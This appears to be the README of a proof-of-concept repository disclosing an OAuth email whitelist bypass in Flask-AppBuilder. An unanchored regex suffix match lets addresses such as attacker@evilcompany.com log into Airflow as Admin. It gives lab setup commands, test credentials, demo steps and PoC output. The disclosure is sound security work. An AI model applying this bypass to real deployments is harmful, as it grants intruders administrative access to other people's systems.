# Flask-AppBuilder OAuth Email Whitelist Bypass (CWE-285)

**Affected**: Flask-AppBuilder ≤ 5.3.1 (latest)  
**Impact**: Authentication bypass → unauthorized access to Apache Airflow, Superset, any FAB app  
**Vector**: `re.search(email + "$", userinfo["email"])` — suffix match instead of exact domain match

## The Bug

FAB's OAuth email whitelist uses `re.search()` without a start anchor:

```python
# flask_appbuilder/security/views.py:748
re.search(email + "$", userinfo["email"])
```

A whitelist of `["company.com"]` matches `attacker@evilcompany.com` because the string *ends with* `company.com`.

## Quick Start

```bash
./setup.sh        # pulls images, starts Airflow + Keycloak
./poc.sh           # runs the bypass demo
./teardown.sh      # stops everything
```

## Pre-created Users (Keycloak)

| User | Email | Password | Should access? |
|------|-------|----------|---------------|
| legit | legit@company.com | password | Yes |
| attacker | attacker@evilcompany.com | password | **No** (but gets in) |
| hacker | hacker@notcompany.com | password | **No** (but gets in) |

## Manual Demo

1. `./setup.sh`
2. Open http://localhost:18080 → "Sign in with keycloak"
3. Login as `attacker` / `password`
4. You're in with **Admin** role — full access to DAGs, connections, variables

> **Note**: The Keycloak login page URL shows `keycloak:8080` (Docker internal hostname).
> This is intentional — it keeps the OIDC issuer consistent between containers.
> If testing manually in a browser, add `127.0.0.1 keycloak` to your `/etc/hosts`.

## Ports

- Airflow: http://localhost:18080
- Keycloak admin: http://localhost:28080 (admin/admin)

## PoC Output

```
Email                                    Access Status
------------------------------------------------------------------------
  legit@company.com                        IN     OK (Admin)
  attacker@evilcompany.com                 IN     BYPASS → Admin
  hacker@notcompany.com                    IN     BYPASS → Admin

[!] 2 unauthorized login(s) — whitelist bypassed
    Attacker bought evilcompany.com → full Airflow Admin
```
